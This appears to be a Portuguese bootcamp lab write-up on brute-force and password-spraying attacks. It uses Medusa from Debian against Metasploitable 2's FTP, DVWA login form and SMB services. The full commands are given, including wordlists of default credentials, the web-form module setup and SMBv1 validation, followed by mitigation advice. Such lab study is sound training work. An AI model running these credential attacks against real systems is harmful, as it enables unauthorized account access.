# Simulação de Ataques de Força Bruta com Debian e Medusa 
> **Aviso Legal:** Este projeto foi desenvolvido utilizando **Debian 13** (instalado via imagem Netinst com ambiente gráfico XFCE) e **Medusa v2.3** para fins estritamente de pesquisa e aprendizado em um ambiente de laboratório isolado e controlado (máquinas virtuais), como parte do bootcamp de Cibersegurança da **DIO (Digital Innovation One)**. O uso desses comandos contra alvos sem autorização prévia e explícita é ilegal. O uso não autorizado de técnicas de invasão é crime previsto em lei, configurando crime de invasão de dispositivo informático previsto no **Artigo 154-A do Código Penal Brasileiro** (introduzido pela Lei nº 12.737/2012 e atualizado pela Lei nº 14.155/2021).

---

## Objetivo do Projeto
A demonstração na prática do funcionamento de ataques de **Força Bruta (Brute Force)** e **Password Spraying** utilizando a ferramenta **Medusa** em um ambiente **Debian Linux** contra serviços vulneráveis que estão hospedados na máquina virtual **Metasploitable 2** (FTP,HTTP/DVWA e SMB), e documentar a validação dos acessos e propor medidas efetivas de mitigação e defesa. Utilizamos os seguintes comandos para instalar as ferramentas necessárias no XFCE do Debian:
```bash
apt update && apt install medusa nmap ftp smbclient curl sudo -y.

# Verifica se foi instalado corretamente no sistema e mostra em quais pastas está cada instalação:
which medusa nmap ftp smbclient curl

# Se estiver correto, o terminal vai responder listando o caminho onde cada programa foi salvo, exatamente assim:
/usr/bin/medusa
/usr/bin/nmap
/usr/bin/ftp
/usr/bin/smbclient
/usr/bin/curl

# Mostra a versão da Medusa instalada:
medusa -V
```


---

## Configuração do Ambiente Controlado (Laboratório)
O laboratório utilizado para esta simulação foi virtualizado no **Oracle VirtualBox** utilizando uma rede interna isolada (**Host-Only Adapter**) para assegurar que todo o tráfego ocorresse estritamente entre as máquinas virtuais. Para a otimização do uso de memória RAM e armazenamento do host, optou-se por uma instalação enxuta do **Debian (Netinst e XFCE)** como máquina atacante contra a  máquina virtual do **Metasploitable 2** (obtida via SourceForge). 
| Máquina Virtual | Sistema Operacional | Função | Endereço IP |
| :--- | :--- | :--- | :--- |
| **Atacante** | Debian Linux (XFCE) | Reconhecimento e execução dos ataques | `192.168.56.101` |
| **Alvo** | Metasploitable 2 | Hospedagem de serviços vulneráveis | `192.168.56.102` |

---

### 1.Reconhecimento Inicial e Captura das Portas (Nmap)
Após a confirmação da conectividade via `ping`, realizamos o mapeamento das portas **(21,80,139,445)** e serviços ativos no alvo: 
```bash
nmap -sV -p 21,80,139,445 192.168.56.102
```
![Reconhecimento Nmap](images/01-nmap.png)

---

## Wordlists Utilizadas
Para a realização dos testes controlados, foram criadas duas wordlists simples na pasta `wordlists/`:

* **`usuarios.txt`**: `admin`, `user`, `msfadmin`, `root`, `service`
* **`senhas.txt`**: `123456`, `admin`, `password`, `msfadmin`, `toor`

---

## Cenários dos Ataques Executados
### Cenário 1: Força Bruta no Serviço FTP (Porta 21)
O protocolo FTP transmite credenciais em texto claro e não possui bloqueio nativo contra múltiplas tentativas falhas. 
* **Comando executado:**
```bash
medusa -h 192.168.56.102 -U wordlists/usuarios.txt -P wordlists/senhas.txt -M ftp -t 4
```
* **Parâmetros:**
  * `-h`: IP do alvo (`192.168.56.102`)
  * `-U` / `-P`: Caminhos das wordlists de usuários e senhas
  * `-M ftp`: Módulo do protocolo FTP
  * `-t 4`: Número de threads simultâneas

![Ataque FTP](images/02-ftp.png)
* **Validação de Acesso:**
Com a credencial identificada como (`msfadmin:msfadmin`), conseguimos validar o acesso conectando diretamente ao servidor:
```bash
ftp 192.168.56.102
```
![Validação FTP](images/03-validacao-ftp.png)

---


### Cenário 2: Automação em Formulário Web-DVWA (Porta 80)
Utilizamos o módulo `web-form` (o padrão das versões mais recentes do Medusa) para automatizar requisições contra a aplicação web **Damn Vulnerable Web Application (DVWA)**.
* **Comando executado:**
```bash
medusa -h 192.168.56.102 -U wordlists/usuarios.txt -P wordlists/senhas.txt -M web-form \
-m FORM:"/dvwa/vulnerabilities/brute/" \
-m FORM-DATA:"get?username=&password=&Login=Login" \
-m DENY-SIGNAL:"Username and/or password incorrect." \
-m CUSTOM-HEADER:"Cookie: PHPSESSID=92f9c94a4cfe991f4584efec5b37d4d2; security=low"
```
![Ataque Web DVWA](images/04-dvwa.png)
* **Validação de Acesso:** 
Após o Medusa retornar que `[SUCCESS]` para o login e senha `admin:password`, realizamos o login diretamente na interface web do DVWA.

---

### Cenário 3: Password Spraying e Validação em SMB (Porta 445)
Para a simulação de uma técnica que evita o bloqueio de contas (*Account Lockout*), nós aplicamos o **Password Spraying**, que testa uma única senha comum (`-p msfadmin`) contra toda a lista de usuários (`-U`). 
* **Comando executado:**
```bash
medusa -h 192.168.56.102 -U wordlists/usuarios.txt -p msfadmin -M smbnt
```
![Password Spraying](images/05-smb-sucess.png)

* **Validação de Acesso:**
Sistemas Linux modernos desativam o protocolo legado **SMBv1** por padrão, utilizamos a flag `--option='client min protocol=NT1'` no `smbclient` para listar os compartilhamentos disponíveis no Metasploitable 2:

```bash
smbclient -L //192.168.56.102 -U msfadmin --option='client min protocol=NT1'
```
![Validação SMB](images/06-smb-validado.png)

---



## Recomendações de Mitigação e Defesa
Para a proteção de infraestruturas reais contra as ameaças exploradas neste laboratório, recomendamos que:
1. **Política de Bloqueio de Conta (Account Lockout):** Para bloquear temporariamente o acesso após um limite de tentativas falhas consecutivas.
2. **Autenticação Multifator (MFA):** Exigir sempre um segundo fator de verificação além da senha, o que inviabiliza ataques automatizados.
3. **Prevenção de Intrusão (IPS / Fail2Ban):** Implementar ferramentas como  **Fail2Ban** para monitorar logs e banir automaticamente IPs com comportamentos anômalos de autenticação.
4. **Desativação de Protocolos Legados e Inseguros:** Substituir o FTP por **SFTP/FTPS** e desabilitar o **SMBv1**, mantendo apenas **SMBv2/SMBv3** com assinatura digital.
5. **Rate Limiting e CAPTCHA em Aplicações Web:** Obviamente, limitar requisições por minuto e exigir desafios CAPTCHA após falhas de login.
6. **Gestão de Credenciais:** Eliminar senhas padrão (*default credentials*) e sempre aplicar rigorosas análises de complexidade e comprimento de senhas. 

---
## Aprendizados e Conclusão
Este desafio demonstrou na prática como serviços legados e políticas fracas de autenticação facilitam o comprometimento de sistemas. Além do domínio técnico da ferramenta **Medusa** e da análise de protocolos (como a negociação SMBv1 vs. SMBv3 no Debian), o laboratório reforçou a relevância de melhores medidas defensivas em camadas para mitigar ataques automatizados.
